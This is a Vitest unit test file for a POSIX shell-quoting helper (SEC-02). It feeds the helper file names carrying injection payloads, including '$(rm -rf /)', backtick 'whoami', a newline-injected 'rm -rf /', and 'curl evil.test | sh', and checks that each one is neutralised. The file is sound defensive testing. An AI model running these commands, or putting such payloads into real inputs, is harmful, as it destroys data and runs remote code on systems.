// @vitest-environment node
import { describe, it, expect } from 'vitest';
import { posixShellQuote } from '../shellQuote';

describe('posixShellQuote (SEC-02)', () => {
    it('wraps ordinary filenames and paths in single quotes', () => {
        expect(posixShellQuote('report.pdf.0x40enc')).toBe("'report.pdf.0x40enc'");
        expect(posixShellQuote('users/1/abc-123.enc')).toBe("'users/1/abc-123.enc'");
        expect(posixShellQuote('https://cloud.example.com/dav/')).toBe("'https://cloud.example.com/dav/'");
    });

    it('handles empty strings safely', () => {
        expect(posixShellQuote('')).toBe("''");
    });

    it('neutralizes command substitution payloads ($(...) and backticks)', () => {
        expect(posixShellQuote('$(id).pdf')).toBe("'$(id).pdf'");
        expect(posixShellQuote('foo$(rm -rf /).pdf.0x40enc')).toBe("'foo$(rm -rf /).pdf.0x40enc'");
        expect(posixShellQuote('`whoami`.pdf')).toBe("'`whoami`.pdf'");
    });

    it('neutralizes double quotes, variables, semicolons, pipes, and redirections', () => {
        expect(posixShellQuote('a"$(id)"b.pdf')).toBe("'a\"$(id)\"b.pdf'");
        expect(posixShellQuote('$HOME/${PATH}')).toBe("'$HOME/${PATH}'");
        expect(posixShellQuote('x; curl evil.test | sh > /tmp/pwn')).toBe(
            "'x; curl evil.test | sh > /tmp/pwn'"
        );
    });

    it('escapes embedded single quotes using POSIX close-escape-reopen idiom', () => {
        expect(posixShellQuote("it's.pdf")).toBe("'it'\\''s.pdf'");
        expect(posixShellQuote("a'$(id)'b")).toBe("'a'\\''$(id)'\\''b'");
        expect(posixShellQuote("'''")).toBe("''\\'''\\'''\\'''");
    });

    it('strips CR, LF, and NUL bytes to prevent multi-line terminal injection', () => {
        expect(posixShellQuote('report.pdf\nrm -rf /')).toBe("'report.pdfrm -rf /'");
        expect(posixShellQuote('report.pdf\r\nid\0evil')).toBe("'report.pdfidevil'");
    });
});
